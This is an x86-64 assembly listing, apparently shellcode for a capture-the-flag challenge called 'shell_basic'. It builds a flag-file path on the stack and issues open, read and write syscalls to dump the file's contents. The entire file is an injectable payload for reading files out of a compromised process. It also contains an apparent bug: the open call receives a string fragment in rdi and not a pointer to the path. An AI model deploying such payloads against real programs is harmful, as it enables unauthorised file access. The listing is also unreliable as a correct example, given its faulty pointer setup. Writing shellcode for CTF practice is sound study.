.global run_sh
; 0x676e6f6f6f6f6f6f6c5f73695f656d616e5f67616c662f63697361625f6c6c6568732f656d6f682f
; /home/shell_basic/flag_name_is_loooooong
run_sh:
    xor rax, rax
    push rax

    mov rax, 0x676e6f6f6f6f6f6f
    push rax

    mov rax, 0x6c5f73695f656d61
    push rax

    mov rax, 0x6e5f67616c662f63
    push rax

    mov rax, 0x697361625f6c6c65
    push rax

    mov rax, 0x68732f656d6f682f
    push rax

    mov rdi, rax
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 0x02
    syscall

    mov rdi, rax
    sub rsp, 0x30
    mov rsi, rsp
    mov rdx, 0x30
    mov rax, 0x00
    syscall

    mov rdi, 1
    mov rax, 0x01
    syscall